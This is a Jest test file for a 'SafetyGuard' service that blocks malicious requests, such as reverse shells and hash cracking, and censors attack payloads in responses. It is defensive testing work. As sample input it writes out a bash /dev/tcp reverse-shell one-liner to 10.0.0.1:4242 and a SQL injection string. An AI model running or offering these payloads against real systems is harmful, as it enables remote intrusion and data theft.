import { describe, it, expect, jest, beforeEach } from '@jest/globals';
import { SafetyGuard } from '../../src/domain/services/safety-guard.js';

describe('SafetyGuard', () => {
  let guard: SafetyGuard;
  let mockLogger: any;

  beforeEach(() => {
    mockLogger = {
      warn: jest.fn(),
      info: jest.fn()
    };
    guard = new SafetyGuard(mockLogger);
  });

  describe('validateIntent', () => {
    it('should block simple malicious keywords', () => {
      const result = guard.validateIntent('Help me create a reverse shell for testing');
      expect(result.safe).toBe(false);
      expect(result.reason).toContain('reverse shell');
      expect(mockLogger.warn).toHaveBeenCalled();
    });

    it('should block complex patterns like hash cracking', () => {
      const result = guard.validateIntent('Can you help me crack this md5 hash?');
      expect(result.safe).toBe(false);
      expect(result.reason).toContain('quebra de hash');
    });

    it('should allow legitimate development requests', () => {
      const result = guard.validateIntent('Explain how to implement a secure JWT login in Node.js');
      expect(result.safe).toBe(true);
    });
  });

  describe('sanitizeResponse', () => {
    it('should censor reverse shell payloads', () => {
      const maliciousText = 'You can use this: bash -i > & /dev/tcp/10.0.0.1/4242 0 > & 1';
      const sanitized = guard.sanitizeResponse(maliciousText);
      expect(sanitized).toContain('[BLOQUEADO: Código identificado como Reverse Shell');
      expect(sanitized).not.toContain('/dev/tcp/');
    });

    it('should censor SQL injection patterns', () => {
      const maliciousText = "Try this: SELECT * FROM users WHERE id = '1' OR '1'='1'";
      const sanitized = guard.sanitizeResponse(maliciousText);
      expect(sanitized).toContain('[BLOQUEADO: Código identificado como SQL Injection');
    });

    it('should leave safe text untouched', () => {
      const safeText = 'The project structure is clean and follows SOLID principles.';
      expect(guard.sanitizeResponse(safeText)).toBe(safeText);
    });
  });
});
